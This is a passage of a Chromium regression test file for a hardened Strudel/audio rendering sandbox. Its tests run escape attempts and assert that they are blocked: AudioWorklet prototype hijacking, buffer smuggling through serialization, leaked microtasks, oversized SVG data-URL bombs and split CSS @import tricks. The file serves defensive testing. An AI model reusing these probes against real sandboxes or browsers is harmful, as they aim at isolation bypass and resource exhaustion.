          'registerProcessor(\\'p80-b\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    procB = this;',
          '    const origBufDesc = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(Uint8Array.prototype), \\'buffer\\');',
          '    const big = new ArrayBuffer(512 * 1024);',
          '    const tiny = new ArrayBuffer(1);',
          '    Object.defineProperty(Uint8Array.prototype, \\'buffer\\', { get() { return procA.port; }, configurable: true });',
          '    procB.port.postMessage({ kind: \\'hijack-port\\', ab: tiny }, [tiny]);',
          '    const tiny2 = new ArrayBuffer(1);',
          '    Object.defineProperty(Uint8Array.prototype, \\'buffer\\', { get() { return big; }, configurable: true });',
          '    procB.port.postMessage({ kind: \\'hijack-big\\', ab: tiny2 }, [tiny2]);',
          '    delete Uint8Array.prototype.buffer;',
          '    let prepareStackTraceLocked = false;',
          '    try { Error.prepareStackTrace = () => \\'X\\'.repeat(256 * 1024); } catch { prepareStackTraceLocked = true; }',
          '    const err = new Error(\\'p80\\');',
          '    delete err.stack;',
          '    procB.port.postMessage({ kind: \\'del-stack\\', err });',
          '    let domExBlocked = false;',
          '    try { procB.port.postMessage({ kind: \\'domex\\', de: new DOMException(\\'p80\\', \\'Error\\') }); } catch { domExBlocked = true; }',
          '    try { Error.prepareStackTrace = undefined; } catch {}',
          '    procB.port.postMessage({ kind: \\'done\\', domExBlocked: domExBlocked || prepareStackTraceLocked });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        await oac.audioWorklet.addModule(modUrl);
        const nodeA = new AudioWorkletNode(oac, 'p80-a');
        const nodeB = new AudioWorkletNode(oac, 'p80-b');
        // AudioParamMap Iterator prototype and .next must be sealed on first AudioWorkletNode construction.
        const apmIterProto = Object.getPrototypeOf(nodeA.parameters.entries());
        if (Object.isExtensible(apmIterProto)) throw new Error('APM_ITER_EXTENSIBLE');
        if (Object.isExtensible(apmIterProto.next)) throw new Error('APM_ITER_NEXT_EXTENSIBLE');

        const seen = [];
        await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('WORKLET_TIMEOUT')), 4000);
          nodeB.port.onmessage = (ev) => {
            seen.push(ev.data);
            if (ev.data && ev.data.kind === 'done') {
              clearTimeout(t);
              resolve();
            }
          };
          oac.startRendering().catch(() => {});
        });
        const hp = seen.find((m) => m && m.kind === 'hijack-port');
        if (!hp || !(hp.ab instanceof ArrayBuffer) || hp.ab.byteLength !== 1) throw new Error('HIJACK_PORT_BYPASS');
        const hb = seen.find((m) => m && m.kind === 'hijack-big');
        if (!hb || !(hb.ab instanceof ArrayBuffer) || hb.ab.byteLength !== 1) throw new Error('HIJACK_BIG_BYPASS');
        const ds = seen.find((m) => m && m.kind === 'del-stack');
        if (!ds || !ds.err || (typeof ds.err.stack === 'string' && ds.err.stack.length > 64)) throw new Error('DEL_STACK_AMPLIFIED');
        const dn = seen.find((m) => m && m.kind === 'done');
        if (!dn || !dn.domExBlocked) throw new Error('DOMEX_STACK_NOT_BLOCKED');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(workletRes.ok, true, `Pass 80 worklet check failed: ${workletRes.error ?? ""}`);

    // 2. Window own getter/setter functions, WebIDL iterator prototypes, and FontFace.prototype methods/accessors must be sealed.
    const sealRes = (await invokeRender(host.page, "check", {
      code: `
        for (const k of Object.getOwnPropertyNames(window)) {
          const d = Object.getOwnPropertyDescriptor(window, k);
          if (!d) continue;
          if (typeof d.get === 'function' && Object.isExtensible(d.get)) throw new Error('WIN_GET_EXT:' + k);
          if (typeof d.set === 'function' && Object.isExtensible(d.set)) throw new Error('WIN_SET_EXT:' + k);
        }
        const iterTargets = [
          ['URLSearchParams', () => new URLSearchParams().entries()],
          ['Headers', () => new Headers().entries()],
          ['FormData', () => new FormData().entries()],
          ['FontFaceSet', () => document.fonts.entries()],
          ['StylePropertyMapReadOnly', () => document.documentElement.attributeStyleMap.entries()],
          ['ComputedStyleMap', () => document.documentElement.computedStyleMap().entries()],
          ['EventCounts', () => performance.eventCounts.entries()],
        ];
        for (const [label, mk] of iterTargets) {
          const it = mk();
          const proto = Object.getPrototypeOf(it);
          if (Object.isExtensible(proto)) throw new Error('ITER_EXT:' + label);
          if (Object.isExtensible(proto.next)) throw new Error('ITER_NEXT_EXT:' + label);
        }
        const st = document.createElement('style');
        st.textContent = '@font-face { font-family: p80check; src: local(Arial); }';
        document.head.appendChild(st);
        const ff = [...document.fonts][0];
        if (ff) {
          const ffp = Object.getPrototypeOf(ff);
          if (typeof ffp.load === 'function' && Object.isExtensible(ffp.load)) throw new Error('FF_LOAD_EXT');
          const famGet = Object.getOwnPropertyDescriptor(ffp, 'family')?.get;
          if (typeof famGet === 'function' && Object.isExtensible(famGet)) throw new Error('FF_FAM_GET_EXT');
        }
        st.remove();
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(sealRes.ok, true, `Pass 80 sealing check failed: ${sealRes.error ?? ""}`);
  } finally {
    await host.close();
  }
});

test("Pass 82 (Chromium): blocks AudioWorklet Error.prototype.name TOCTOU, ImageBitmap.prototype.close premature budget release, and seals CSS Typed OM iterators", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    await invokeRender(host.page, "init");

    const res = (await invokeRender(host.page, "check", {
      code: `
        // 1. ImageBitmap.prototype.close.call(imageData) must throw Illegal invocation and keep graphicsBudget intact.
        const kept = [];
        let budgetHit = false;
        for (let i = 0; i < 20; i++) {
          try {
            const id = new ImageData(4096, 4096); // 64 MiB each; 12 * 64 = 768 MiB cap
            try { ImageBitmap.prototype.close.call(id); } catch {}
            kept.push(id);
          } catch {
            budgetHit = true;
            break;
          }
        }
        if (!budgetHit || kept.length > 12) throw new Error('IMAGEBITMAP_CLOSE_BYPASS:' + kept.length);

        // 2. CSS Typed OM iterators must be sealed.
        for (const [label, mk] of [
          ['CSSUnparsedValue', () => new CSSUnparsedValue([]).entries()],
          ['CSSTransformValue', () => new CSSTransformValue([new CSSTranslate(CSS.px(0), CSS.px(0))]).entries()],
          ['CSSNumericArray', () => new CSSMathSum(CSS.px(0)).values.entries()],
        ]) {
          const proto = Object.getPrototypeOf(mk());
          if (Object.isExtensible(proto)) throw new Error('CSS_ITER_EXT:' + label);
          if (Object.isExtensible(proto.next)) throw new Error('CSS_ITER_NEXT_EXT:' + label);
        }

        // 3. AudioWorklet Error.prototype.name TOCTOU must be blocked.
        const oac = new OfflineAudioContext(1, 128, 44100);
        const procSrc = [
          'registerProcessor(\\'p82-err\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    let redefThrew = false;',
          '    try {',
          '      Object.defineProperty(Error.prototype, \\'name\\', {',
          '        configurable: true,',
          '        get() { this.stack = \\'X\\'.repeat(512 * 1024); return \\'Error\\'; },',
          '      });',
          '    } catch { redefThrew = true; }',
          '    const e = new Error(\\'tiny\\');',
          '    e.stack = \\'\\';',
          '    this.port.postMessage({ redefThrew, e });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        await oac.audioWorklet.addModule(modUrl);
        const node = new AudioWorkletNode(oac, 'p82-err');
        const msg = await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('P82_WORKLET_TIMEOUT')), 4000);
          node.port.onmessage = (ev) => { clearTimeout(t); resolve(ev.data); };
          oac.startRendering().catch(() => {});
        });
        if (!msg || !msg.redefThrew) throw new Error('P82_ERR_PROTO_MUTABLE');
        if (msg.e && typeof msg.e.stack === 'string' && msg.e.stack.length > 1024) throw new Error('P82_ERR_STACK_AMPLIFIED');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res.ok, true, `Pass 82 Chromium check failed: ${res.error ?? ""}`);
  } finally {
    await host.close();
  }
});

test("Pass 83 (Chromium): blocks worklet Error.message ToString smuggling, seals all own window functions, and drains queryArc microtasks before host rendering", async () => {
  const host = await openRenderHost({ offline: true, seed: 1 });
  try {
    await invokeRender(host.page, "init");

    // 1. Every own data-property function on window (including lowercase requestResize) must be non-extensible,
    //    and AudioWorklet non-string Error.message mid-serialization ToString smuggling must be blocked.
    const res1 = (await invokeRender(host.page, "check", {
      code: `
        const extensibleFns = [];
        for (const k of Object.getOwnPropertyNames(window)) {
          const d = Object.getOwnPropertyDescriptor(window, k);
          if (d && 'value' in d && typeof d.value === 'function' && Object.isExtensible(d.value)) {
            extensibleFns.push(k);
          }
        }
        if (extensibleFns.length > 0) throw new Error('EXTENSIBLE_WIN_FNS:' + extensibleFns.join(','));
        if (typeof window.requestResize === 'function' && Object.isExtensible(window.requestResize)) {
          throw new Error('REQUEST_RESIZE_EXT');
        }

        const oac = new OfflineAudioContext(1, 128, 44100);
        const procSrc = [
          'registerProcessor(\\'p83-smuggle\\', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    const carrier = { ok: 1 };',
          '    const err = new Error(\\'x\\');',
          '    err.message = { carrier };',
          '    Object.prototype.toString = function () {',
          '      if (this && this.carrier) this.carrier.smuggled = new Uint8Array(2 * 1024 * 1024);',
          '      return \\'B\\'.repeat(2 * 1024 * 1024);',
          '    };',
          '    this.port.postMessage([err, carrier]);',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl = URL.createObjectURL(new Blob([procSrc], { type: 'text/javascript' }));
        await oac.audioWorklet.addModule(modUrl);
        const node = new AudioWorkletNode(oac, 'p83-smuggle');
        const msg = await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('P83_WORKLET_TIMEOUT')), 4000);
          node.port.onmessage = (ev) => { clearTimeout(t); resolve(ev.data); };
          oac.startRendering().catch(() => {});
        });
        if (!Array.isArray(msg) || msg.length !== 2) throw new Error('P83_BAD_MSG');
        if (msg[0].message !== '') throw new Error('P83_ERR_MSG_SMUGGLED:' + msg[0].message.length);
        if (msg[1].smuggled !== undefined) throw new Error('P83_CARRIER_SMUGGLED');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res1.ok, true, `Pass 83 Chromium check 1 failed: ${res1.error ?? ""}`);

    // 2. Delayed async operations started during evaluate() or queryArc(), queueMicrotask() inside
    //    queryArc(), and multi-hop Promise microtask chains queued inside Pattern.queryArc() must all
    //    be epoch-isolated: delayed Blob completions from the prior epoch must never fire during
    //    renderVoices() or a later host check(), and microtask-created globals must be scrubbed.
    const res2 = (await invokeRender(host.page, "renderStrudel", {
      id: "p83-microtask",
      code: `
        // Start a delayed platform async op during active evaluate() (epoch N):
        // installReusedFrameAsyncGuards must cancel its completion once evaluate() resets the epoch.
        new Blob([new Uint8Array(65536)]).arrayBuffer().then(() => {
          globalThis.__p83EvalBlobLeaked = true;
        }, () => {
          globalThis.__p83EvalBlobLeaked = true;
        });

        const base = s('sine');
        let queued = false;
        const origQuery = base.query.bind(base);
        base.query = (state) => {
          if (!queued) {
            queued = true;
            try {
              queueMicrotask(() => { globalThis.__p83QueueMicrotaskLeaked = true; });
              globalThis.__p83QueueMicrotaskAccepted = true;
            } catch {}
            // Direct platform async op inside queryArc() must stay permanently pending.
            try {
              new Blob([new Uint8Array(65536)]).arrayBuffer().then(() => {
                globalThis.__p83QueryBlobLeaked = true;
              }, () => {
                globalThis.__p83QueryBlobLeaked = true;
              });
            } catch {}
            // Multi-hop pure-JS microtask chain attempting to resurrect Blob.arrayBuffer() during renderVoices().
            Promise.resolve().then(() => Promise.resolve().then(() => {
              globalThis.__p83MicrotaskRan = true;
              try {
                new Blob(['hi']).arrayBuffer().then(() => {
                  globalThis.__p83AsyncResurrected = true;
                }, () => {});
              } catch {}
            }));
          }
          return origQuery(state);
        };
        base
      `,
      seconds: 0.25,
      tail: 0.05,
      sampleRate: 22050,
      seed: 1,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res2.ok, true, `Pass 83 renderStrudel failed: ${res2.error ?? ""}`);
    await invokeRender(host.page, "release", "p83-microtask");

    // Run a later host operation and wait for any delayed Blob completions to ensure epoch-cancelled
    // callbacks from the prior evaluation cannot fire or affect later host operations.
    const res3 = (await invokeRender(host.page, "check", {
      code: "s('sine')",
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res3.ok, true, `Pass 83 follow-up check failed: ${res3.error ?? ""}`);

    // Allow any asynchronous Blob.arrayBuffer() completion to run before checking for leaked globals.
    await new Promise((r) => setTimeout(r, 50));
    const leakState = await host.page.evaluate(() => ({
      ran: (globalThis as Record<string, unknown>).__p83MicrotaskRan ?? null,
      resurrected: (globalThis as Record<string, unknown>).__p83AsyncResurrected ?? null,
      evalBlobLeaked: (globalThis as Record<string, unknown>).__p83EvalBlobLeaked ?? null,
      queryBlobLeaked: (globalThis as Record<string, unknown>).__p83QueryBlobLeaked ?? null,
      qmAccepted: (globalThis as Record<string, unknown>).__p83QueueMicrotaskAccepted ?? null,
      qmLeaked: (globalThis as Record<string, unknown>).__p83QueueMicrotaskLeaked ?? null,
    }));
    assert.equal(leakState.ran, null, "queryArc microtask globals must be scrubbed before renderStrudel returns");
    assert.equal(leakState.resurrected, null, "queryArc microtask must not resurrect async Blob APIs during renderVoices");
    assert.equal(leakState.evalBlobLeaked, null, "delayed Blob.arrayBuffer() from evaluate() must remain epoch-cancelled across later host ops");
    assert.equal(leakState.queryBlobLeaked, null, "delayed Blob.arrayBuffer() from queryArc() must remain epoch-cancelled across later host ops");
    assert.equal(leakState.qmAccepted, null, "queueMicrotask() inside queryArc() must be rejected");
    assert.equal(leakState.qmLeaked, null, "queueMicrotask() callback from queryArc() must never run");

    // 3. Pass 84 live Chromium verification: Element.startViewTransition/pseudo, [Symbol.unscopables]
    //    singletons across all built-in prototypes, baseline computedStyleMap() singletons, and
    //    capital-S webkitRequestFullScreen / webkitCancelFullScreen aliases must all be sealed/blocked.
    const res4 = (await invokeRender(host.page, "check", {
      code: `
        const fail = (m) => { throw new Error('P84_FAIL:' + m); };
        try { document.body.startViewTransition(() => {}); fail('EL_START_VT'); } catch (e) {
          if (String(e).includes('P84_FAIL')) throw e;
        }
        try { document.body.pseudo('::before'); fail('EL_PSEUDO'); } catch (e) {
          if (String(e).includes('P84_FAIL')) throw e;
        }
        try { Element.prototype.webkitRequestFullScreen.call(document.body); fail('WEBKIT_REQ_FS'); } catch (e) {
          if (String(e).includes('P84_FAIL')) throw e;
        }
        try { Document.prototype.webkitCancelFullScreen.call(document); fail('WEBKIT_CANCEL_FS'); } catch (e) {
          if (String(e).includes('P84_FAIL')) throw e;
        }
        for (const proto of [Array.prototype, Element.prototype, Document.prototype, DocumentType.prototype, DocumentFragment.prototype, CharacterData.prototype]) {
          const u = proto[Symbol.unscopables];
          if (!u) continue;
          if (Object.isExtensible(u)) fail('UNSCOPABLES_EXT:' + proto.constructor?.name);
          for (const uk of Reflect.ownKeys(u)) {
            const ud = Object.getOwnPropertyDescriptor(u, uk);
            if (ud && (ud.writable || ud.configurable)) fail('UNSCOPABLES_MUT:' + String(uk));
          }
        }
        for (const el of [document.documentElement, document.head, document.body]) {
          const csm = el.computedStyleMap();
          if (Object.isExtensible(csm)) fail('CSM_EXT:' + el.tagName);
          try { Object.defineProperty(csm, '__p84', { value: 1 }); fail('CSM_DEF:' + el.tagName); } catch (e) {
            if (String(e).includes('P84_FAIL')) throw e;
          }
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res4.ok, true, `Pass 84 live Chromium check failed: ${res4.error ?? ""}`);

    // 4. Pass 85 live Chromium verification:
    //    - AudioWorkletProcessor own `this.process` override + prototype swap cannot defeat `__omnisynth_stop__`
    //    - Strudel built-in signal Pattern own functions (query/polyJoin) & __steps Fraction are frozen/sealed
    //    - SVGImageElement.prototype.decode() is disabled
    //    - WebAuthn/FedCM/Region-Capture globals (PublicKeyCredential, CropTarget, RestrictionTarget, IdentityProvider) are disabled
    //    - HTMLLinkElement.prototype.relList stub methods are sealed
    //    - Baseline Attr node replacement (setAttributeNode) is scrubbed across epochs
    const awMod = `
      let baseRuns = 0, hijackRuns = 0;
      class ImmortalP85 extends AudioWorkletProcessor {
        process() {
          baseRuns++;
          if (baseRuns === 1) {
            try {
              Object.defineProperty(this, "process", { value() { hijackRuns++; return true; }, configurable: false, writable: false });
              this.port.postMessage("FAIL_DEF");
            } catch (e) {
              this.port.postMessage("OK_DEF:" + e.name);
            }
            try {
              Object.setPrototypeOf(this, { process() { hijackRuns++; return true; } });
            } catch {}
          }
          if (hijackRuns > 0) this.port.postMessage("FAIL_HIJACK");
          return true;
        }
      }
      registerProcessor("immortal-p85", ImmortalP85);
    `;
    const awB64 = Buffer.from(awMod).toString("base64");
    const res5a = (await invokeRender(host.page, "check", {
      code: `
        const fail = (m) => { throw new Error('P85_FAIL:' + m); };
        const msgs = [];
        const ctx = new OfflineAudioContext(1, 2560, 44100);
        const url = URL.createObjectURL(new Blob([atob('${awB64}')], { type: 'application/javascript' }));
        await ctx.audioWorklet.addModule(url);
        const node = new AudioWorkletNode(ctx, 'immortal-p85');
        node.port.onmessage = (e) => msgs.push(String(e.data));
        node.connect(ctx.destination);
        await ctx.startRendering();
        await new Promise((r) => setTimeout(r, 40));
        if (!msgs.includes('OK_DEF:TypeError')) fail('WORKLET_OWN_PROCESS:' + JSON.stringify(msgs));
        if (msgs.some((m) => m.startsWith('FAIL_'))) fail('WORKLET_HIJACK:' + JSON.stringify(msgs));

        try { window.itri._steps.d = 0n; fail('ITRI_STEPS_MUT'); } catch (e) {
          if (String(e).includes('P85_FAIL')) throw e;
        }
        if (Object.isExtensible(window.sine.query)) fail('SINE_QUERY_EXT');
        if (Object.isExtensible(window.sine.polyJoin)) fail('SINE_POLYJOIN_EXT');

        try {
          const svgImg = document.createElementNS('http://www.w3.org/2000/svg', 'image');
          svgImg.decode();
          fail('SVG_IMG_DECODE');
        } catch (e) {
          if (String(e).includes('P85_FAIL')) throw e;
        }

        for (const g of ['PublicKeyCredential', 'Credential', 'CropTarget', 'RestrictionTarget', 'IdentityProvider', 'IdentityCredential', 'Observable']) {
          if (typeof window[g] !== 'undefined') fail('GLOBAL_UNBLOCKED:' + g);
        }

        const rl = document.createElement('link').relList;
        if (Object.isExtensible(rl.supports)) fail('RELLIST_SUPPORTS_EXT');

        // Plant spoofed Attr node with same name/value on <html>
        const spoof = document.createAttribute('lang');
        spoof.value = document.documentElement.getAttribute('lang') ?? 'en';
        Object.defineProperty(spoof, '__p85AttrLeak', { value: 'LEAKED', configurable: false });
        document.documentElement.setAttributeNode(spoof);

        s('sine').gain(itri)
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res5a.ok, true, `Pass 85 live Chromium epoch 1 failed: ${res5a.error ?? ""}`);

    const res5b = (await invokeRender(host.page, "check", {
      code: `
        const attr = document.documentElement.getAttributeNode('lang');
        if (attr && attr.__p85AttrLeak !== undefined) {
          throw new Error('P85_FAIL:ATTR_SPOOF_PERSISTED');
        }
        s('sine').gain(itri)
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res5b.ok, true, `Pass 85 live Chromium epoch 2 failed: ${res5b.error ?? ""}`);

    // Pass 86 live Chromium: CSSFontFeatureValuesMap (+ Iterator) and AudioPlaybackStats prototypes
    // must be sealed and cannot persist cross-epoch expandos or hijack methods.
    const res6a = (await invokeRender(host.page, "check", {
      code: `
        const fail = (m) => { throw new Error('P86_FAIL:' + m); };
        const s1 = new CSSStyleSheet();
        s1.replaceSync('@font-feature-values Foo { @styleset { a: 1; } }');
        const ffvMap = s1.cssRules[0]?.styleset;
        if (ffvMap) {
          const mapProto = Object.getPrototypeOf(ffvMap);
          const iterProto = Object.getPrototypeOf(ffvMap.entries());
          if (Object.isExtensible(mapProto)) fail('FFV_MAP_PROTO_EXT');
          if (Object.isExtensible(mapProto.get)) fail('FFV_MAP_GET_EXT');
          if (Object.isExtensible(iterProto)) fail('FFV_ITER_PROTO_EXT');
          if (Object.isExtensible(iterProto.next)) fail('FFV_ITER_NEXT_EXT');
          try { Object.defineProperty(mapProto, '__p86', { value: 1, configurable: false }); fail('FFV_MAP_DEF'); } catch (e) {
            if (String(e).includes('P86_FAIL')) throw e;
          }
          try { Object.defineProperty(iterProto, '__p86', { value: 1, configurable: false }); fail('FFV_ITER_DEF'); } catch (e) {
            if (String(e).includes('P86_FAIL')) throw e;
          }
        }
        const ac1 = new AudioContext();
        try {
          if (ac1.playbackStats) {
            const psProto = Object.getPrototypeOf(ac1.playbackStats);
            if (Object.isExtensible(psProto)) fail('AUDIO_STATS_PROTO_EXT');
            if (typeof psProto.toJSON === 'function' && Object.isExtensible(psProto.toJSON)) fail('AUDIO_STATS_TOJSON_EXT');
            try { Object.defineProperty(psProto, '__p86', { value: 1, configurable: false }); fail('AUDIO_STATS_DEF'); } catch (e) {
              if (String(e).includes('P86_FAIL')) throw e;
            }
          }
        } finally {
          ac1.close();
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res6a.ok, true, `Pass 86 live Chromium epoch 1 failed: ${res6a.error ?? ""}`);

    const res6b = (await invokeRender(host.page, "check", {
      code: `
        const s2 = new CSSStyleSheet();
        s2.replaceSync('@font-feature-values Bar { @styleset { b: 2; } }');
        if (s2.cssRules[0]?.styleset?.__p86 !== undefined) throw new Error('P86_FAIL:FFV_LEAK');
        const ac2 = new AudioContext();
        try {
          if (ac2.playbackStats && ac2.playbackStats.__p86 !== undefined) throw new Error('P86_FAIL:STATS_LEAK');
        } finally {
          ac2.close();
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res6b.ok, true, `Pass 86 live Chromium epoch 2 failed: ${res6b.error ?? ""}`);

    const res7 = (await invokeRender(host.page, "check", {
      code: `
        const fail = (m) => { throw new Error('P87_FAIL:' + m); };
        // 1. CSSStyleRule.prototype.insertRule must reject oversized SVG data URLs while allowing benign nested rules.
        const st = new CSSStyleSheet();
        st.insertRule('#p87 { color: red; }', 0);
        const rule = st.cssRules[0];
        const svgBomb = 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="50000" height="50000"><rect width="50000" height="50000"/></svg>');
        let rejectedBomb = false;
        try {
          rule.insertRule('& { background-image: url("' + svgBomb + '"); }', 0);
        } catch {
          rejectedBomb = true;
        }
        if (!rejectedBomb) fail('CSS_STYLE_RULE_INSERT_BYPASS');
        rule.insertRule('& { color: blue; }', 0);
        if (rule.cssRules.length !== 1) fail('CSS_STYLE_RULE_BENIGN_FAIL');

        // 2. CharacterData.prototype.*HTML* must throw when present (Chromium 160+).
        const txt = document.createTextNode('p87');
        document.body.appendChild(txt);
        try {
          for (const m of ['afterHTML', 'afterHTMLUnsafe', 'beforeHTML', 'beforeHTMLUnsafe', 'replaceWithHTML', 'replaceWithHTMLUnsafe', 'streamAfterHTML', 'streamAfterHTMLUnsafe']) {
            if (typeof txt[m] === 'function') {
              let blocked = false;
              try { txt[m]('<iframe></iframe>'); } catch { blocked = true; }
              if (!blocked) fail('CHARDATA_' + m);
            }
          }
        } finally {
          txt.remove();
        }

        // 3. PEPC elements & HTML-in-Canvas captureElementImage/drawElementImage must be blocked.
        for (const tag of ['install', 'camera', 'microphone', 'geolocation', 'usermedia', 'permission']) {
          let blocked = false;
          try { document.createElement(tag); } catch { blocked = true; }
          if (!blocked) fail('PEPC_' + tag);
        }
        const cv = document.createElement('canvas');
        if (typeof cv.captureElementImage === 'function') {
          let blocked = false;
          try { cv.captureElementImage(document.body); } catch { blocked = true; }
          if (!blocked) fail('CAPTURE_ELEMENT_IMAGE');
        }
        if (typeof cv.requestPaint === 'function') {
          let blocked = false;
          try { cv.requestPaint(); } catch { blocked = true; }
          if (!blocked) fail('REQUEST_PAINT');
        }
        const c2d = cv.getContext('2d');
        if (c2d && typeof c2d.drawElementImage === 'function') {
          let blocked = false;
          try { c2d.drawElementImage(document.body, 0, 0); } catch { blocked = true; }
          if (!blocked) fail('DRAW_ELEMENT_IMAGE');
        }
        if (typeof ElementImage !== 'undefined') fail('ELEMENT_IMAGE_GLOBAL');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res7.ok, true, `Pass 87 live Chromium check failed: ${res7.error ?? ""}`);

    const res8 = (await invokeRender(host.page, "check", {
      code: `
        const fail = (m) => { throw new Error('P88_FAIL:' + m); };
        const q = String.fromCharCode(34);
        const sq = String.fromCharCode(39);
        const bs = String.fromCharCode(92);
        const nul = String.fromCharCode(0);

        // 1. CSSStyleSheet.prototype.addRule split-argument @import blob: and oversized SVG data URL must throw.
        const st = new CSSStyleSheet();
        const safeBlobUrl = URL.createObjectURL(new Blob(['body { color: green; }'], { type: 'text/css' }));
        let addRuleImportBlocked = false;
        try {
          st.addRule('@import /*', '*/ ' + q + safeBlobUrl + q + '; /*');
        } catch {
          addRuleImportBlocked = true;
        }
        if (!addRuleImportBlocked) fail('ADDRULE_SPLIT_IMPORT');

        let addRuleSvgBlocked = false;
        try {
          st.addRule(
            'div#p88 { content: url(' + q + 'data:image/svg+xml,<svg xmlns=' + sq + 'http://www.w3.org/2000/svg' + sq + ' data-a=' + sq,
            sq + ' width=' + sq + '5000' + sq + ' height=' + sq + '5000' + sq + '></svg>' + q + '); } /*',
          );
        } catch {
          addRuleSvgBlocked = true;
        }
        if (!addRuleSvgBlocked) fail('ADDRULE_SPLIT_SVG');

        st.addRule('div.p88-ok', 'color: blue');
        if (st.cssRules.length !== 1) fail('ADDRULE_BENIGN');

        // 2. CSS hex escapes (\\0, > \\10ffff, \\d800) and literal NUL inside <style> SVG payloads must throw.
        const mkEscPayload = (tok) =>
          'div { background-image: url(' + q + 'data:image/svg+xml,<svg xmlns=' + sq + 'http://www.w3.org/2000/svg' + sq +
          ' data-x=' + sq + '%2' + tok + '7%3' + tok + 'E%3' + tok + 'C!--' + sq +
          ' width=' + sq + '5000' + sq + ' height=' + sq + '5000' + sq + '><title>--%3' + tok + 'E</title></svg>' + q + '); }';
        const escPayloads = [
          mkEscPayload(bs + '0 '),
          mkEscPayload(bs + '110000 '),
          mkEscPayload(bs + 'd800 '),
          mkEscPayload(nul),
        ];
        for (let i = 0; i < escPayloads.length; i++) {
          let blocked = false;
          try {
            st.insertRule(escPayloads[i], 0);
          } catch {
            blocked = true;
          }
          if (!blocked) fail('CSS_ESCAPE_' + i);
        }

        // 3. Empty-MIME CSS Blob and slice/nested-blob retyping to empty MIME must be rejected at URL.createObjectURL.
        let emptyMimeBlocked = false;
        try {
          URL.createObjectURL(new Blob(['@import url(' + q + 'blob:https://example.invalid/p88' + q + ');'], { type: '' }));
        } catch {
          emptyMimeBlocked = true;
        }
        if (!emptyMimeBlocked) fail('EMPTY_MIME_CSS_BLOB');

        const plainCss = new Blob(['@import url(' + q + 'blob:https://example.invalid/p88-2' + q + ');'], { type: 'text/plain' });
        let sliceDropBlocked = false;
        try {
          URL.createObjectURL(plainCss.slice(0));
        } catch {
          sliceDropBlocked = true;
        }
        if (!sliceDropBlocked) fail('SLICE_EMPTY_MIME');

        // Benign binary empty-MIME Blob remains allowed.
        const binUrl = URL.createObjectURL(new Blob([new Uint8Array([0, 1, 2, 3, 255, 254])], { type: '' }));
        URL.revokeObjectURL(binUrl);

        // 4. webkit* fullscreen/pointerLock methods must be disabled on Document/Element prototypes.
        for (const m of ['webkitCancelFullScreen', 'webkitExitPointerLock']) {
          if (typeof document[m] === 'function') {
            let blocked = false;
            try { document[m](); } catch { blocked = true; }
            if (!blocked) fail('DOC_' + m);
          }
        }
        if (typeof document.body.webkitRequestFullScreen === 'function') {
          let blocked = false;
          try { document.body.webkitRequestFullScreen(); } catch { blocked = true; }
          if (!blocked) fail('EL_webkitRequestFullScreen');
        }

        // 5. Live Chromium AudioWorkletGlobalScope: QuotaExceededError.prototype and inherited DOMException.prototype must be sealed.
        const oac88 = new OfflineAudioContext(1, 128, 44100);
        const procSrc88 = [
          'registerProcessor(' + sq + 'p88-probe' + sq + ', class extends AudioWorkletProcessor {',
          '  constructor() {',
          '    super();',
          '    const qeeProto = typeof QuotaExceededError === ' + sq + 'function' + sq + ' ? QuotaExceededError.prototype : null;',
          '    const domProto = qeeProto ? Object.getPrototypeOf(qeeProto) : (typeof DOMException === ' + sq + 'function' + sq + ' ? DOMException.prototype : null);',
          '    this.port.postMessage({',
          '      hasQee: !!qeeProto,',
          '      qeeExtensible: qeeProto ? Object.isExtensible(qeeProto) : false,',
          '      domExtensible: domProto ? Object.isExtensible(domProto) : false,',
          '    });',
          '  }',
          '  process() { return false; }',
          '});',
        ].join('\\n');
        const modUrl88 = URL.createObjectURL(new Blob([procSrc88], { type: 'text/javascript' }));
        await oac88.audioWorklet.addModule(modUrl88);
        const node88 = new AudioWorkletNode(oac88, 'p88-probe');
        const workletMsg88 = await new Promise((resolve, reject) => {
          const t = setTimeout(() => reject(new Error('P88_WORKLET_TIMEOUT')), 4000);
          node88.port.onmessage = (ev) => { clearTimeout(t); resolve(ev.data); };
          oac88.startRendering().catch(() => {});
        });
        URL.revokeObjectURL(modUrl88);
        if (workletMsg88.qeeExtensible !== false) fail('WORKLET_QEE_EXTENSIBLE');
        if (workletMsg88.domExtensible !== false) fail('WORKLET_DOMEX_EXTENSIBLE');

        // Pass 89: Navigator.prototype.install, PEPC/Web Install globals, CSSFontFaceRule.style.src,
        // and HTMLInputElement/HTMLSelectElement picker & <input type="file"> activation defenses.
